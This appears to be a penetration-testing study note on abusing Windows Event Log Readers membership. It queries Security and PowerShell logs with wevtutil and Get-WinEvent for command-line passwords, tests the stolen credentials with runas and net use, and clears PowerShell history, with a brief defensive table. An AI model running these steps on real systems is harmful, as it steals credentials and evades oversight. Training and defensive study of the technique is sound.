# 05 — Event Log Readers Exploitation
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ WINPE_HUB]]

> [!TLDR]
> **WHEN:** Your user is a member of the `Event Log Readers` group and Process Creation Auditing (Event ID 4688) is enabled.
>
> **FLOW:** VERIFY GROUP → QUERY SECURITY LOG → FILTER FOR CLI PATTERNS (`/user`, `password`) → EXTRACT CREDENTIALS
>
> **PRIMARY CHECKS:** `net localgroup`, `wevtutil`, `Get-WinEvent`, Event ID 4688
>
> **GOAL:** Harvest cleartext credentials, API keys, or service account passwords inadvertently exposed in command-line arguments logged by the OS.

---

## 🎯 OBJECTIVE

Abuse the `Event Log Readers` group membership to read the Windows Security event log. When administrators enable command-line process auditing, sensitive data (like `net use /user:admin Password123`) is logged in plaintext, providing a direct path to credential theft without active exploitation.

---

# 🔎 01 — DISCOVERY

## Automated

```powershell
# WinPEAS will flag this group membership
.\winPEAS.exe quiet cmd

# Check current user's group memberships
whoami /groups | findstr "Event Log Readers"
```

## Manual

### Group Verification

```cmd
# Verify membership in Event Log Readers
net localgroup "Event Log Readers"

# Expected output should list your current user:
# Members
# -------------------------------------------------------------------------------
# logger
```

> [!CHECK]  
> **Look for:**
> - Membership in `BUILTIN\Event Log Readers` (SID: S-1-5-32-573).
> - Confirmation that Process Creation auditing is enabled (Event ID 4688 includes "Process Command Line").

---

# 🧭 02 — DECISION TREE

```text
                     EVENT LOG READERS GROUP
                          │
                          ▼
                 Verify Access to Security Log
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Query Event ID 4688  Check PowerShell Operational Log
              (wevtutil / Get-WinEvent) (Often readable by standard users)
                    │           │
                    ▼           ▼
              Filter for Keywords:    Filter for Keywords:
              "/user", "password",    "credential", "password", 
              "net use", "psexec"     "invoke-command"
                    │           │
                    ▼           ▼
              Parse Command Line  Parse Script Block/Message
                    │           │
                    ▼           ▼
              Extract Cleartext Creds  Extract Cleartext Creds
                    │
                    ▼
              Validate & Use for Lateral Movement
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — `wevtutil` Command Line Extraction

> [!WHEN]  
> You have a standard CMD shell and need to quickly grep the Security log for credential patterns.

### EXPLOIT
```cmd
# Search for network authentication patterns
wevtutil qe Security /rd:true /f:text | findstr "/user"

# Search for explicit password parameters
wevtutil qe Security /rd:true /f:text | findstr "password="

# Search for specific target user (e.g., "mary")
wevtutil qe Security /rd:true /f:text | findstr "mary"

# Combine patterns for higher fidelity
wevtutil qe Security /rd:true /f:text | findstr "net use.*mary"
```

### VERIFY
Look for output resembling:
`Process Command Line: net use T: \\fs01\backups /user:tim MyStr0ngP@ssword`

---

## Attack Vector 2 — PowerShell `Get-WinEvent` Analysis

> [!WHEN]  
> You have a PowerShell session and want structured object output for easier parsing.

### EXPLOIT
```powershell
# Filter Event ID 4688 for "/user" in the command line (Property index 8 is CommandLine)
Get-WinEvent -LogName Security | Where-Object { $_.Id -eq 4688 -and $_.Properties[8].Value -like '*/user*' } | Select-Object @{Name='CommandLine';Expression={ $_.Properties[8].Value }}

# Search for PowerShell credential usage
Get-WinEvent -LogName Security | Where-Object { $_.Id -eq 4688 -and $_.Properties[8].Value -like '*-Credential*' } | Select-Object @{Name='CommandLine';Expression={ $_.Properties[8].Value }}
```

> [!WARNING]  
> `Get-WinEvent` can be slow on large logs. Use `wevtutil` piped to `findstr` for faster, raw text searching if performance is an issue.

---

## Attack Vector 3 — PowerShell Operational Logs

> [!WHEN]  
> Security log access is restricted or heavily filtered, but PowerShell Operational logging (Event ID 4104 - Script Block Logging) is enabled. *Note: This log is often readable by standard users without Event Log Readers membership.*

### EXPLOIT
```powershell
# Search for passwords in PowerShell operational logs
Get-WinEvent -LogName "Microsoft-Windows-PowerShell/Operational" | Where-Object { $_.Message -like '*password*' -or $_.Message -like '*credential*' }

# Search for specific user activity
Get-WinEvent -LogName "Microsoft-Windows-PowerShell/Operational" | Where-Object { $_.Message -like '*mary*' }
```

---

# 🧪 04 — VERIFICATION

After extracting a potential credential:

```cmd
# Test the credentials immediately via SMB/RDP/WinRM
net use \\target\share /user:DOMAIN\mary ExtractedPassword123
runas /user:DOMAIN\mary cmd.exe
```

> [!SUCCESS]  
> Authentication succeeds, confirming the log-contained credential is valid and active.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Reading logs is generally read-only and low-risk, but excessive querying can generate load or trigger SIEM alerts.

### Action
- No file system cleanup required.
- Clear PowerShell command history: `Remove-Item (Get-PSReadlineOption).HistorySavePath`
- Avoid clearing the actual event logs (Event ID 1102), as this is a massive red flag.

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
EVENT LOG READERS EXPLOITATION
│
├── Verify Group (net localgroup "Event Log Readers")
├── Confirm Event ID 4688 Logging
├── Query Security Log (wevtutil / Get-WinEvent)
├── Filter CLI Args (/user, password, net use)
├── Extract Cleartext Credentials
└── Validate via Lateral Movement
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Check Membership|`net localgroup "Event Log Readers"`|
|Quick CLI Grep|`wevtutil qe Security /rd:true /f:text \| findstr "/user"`|
|Targeted User Search|`wevtutil qe Security /rd:true /f:text \| findstr "mary"`|
|Structured PS Query|`Get-WinEvent -LogName Security \| ? { $_.Id -eq 4688 -and $_.Properties[8].Value -like '*password*' }`|
|PS Operational Log|`Get-WinEvent -LogName "Microsoft-Windows-PowerShell/Operational" \| ? { $_.Message -like '*cred*' }`|
|Test Extracted Cred|`runas /user:DOMAIN\user cmd.exe`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|Log Harvesting|High volume of Event ID 4656/4663 on Security log|Restrict `Event Log Readers` membership; Monitor group changes|
|Credential Exposure|Event ID 4688 containing `password` or `/user`|**Never** pass credentials via CLI; Use Credential Manager or secure vaults|
|PowerShell Log Access|Event ID 4104 parsing by non-admins|Restrict access to Operational logs via GPO|
|Log Clearing|Event ID 1102 (Audit log cleared)|Alert immediately on 1102; Forward logs to external SIEM|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **Logging is a double-edged sword.** While intended for defense, Process Creation auditing (Event ID 4688) is one of the most reliable sources of cleartext credentials in Windows environments. Administrators frequently forget that `net use /user:admin Password` is logged in plain text for anyone with log access to read.

> [!TLDR]  
> **1. Verify Group → 2. `wevtutil` for `/user` or `password` → 3. Parse Command Line → 4. Validate Creds → 5. Move Laterally.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ WINPE_HUB]]  ·  Manual home → [[README]]

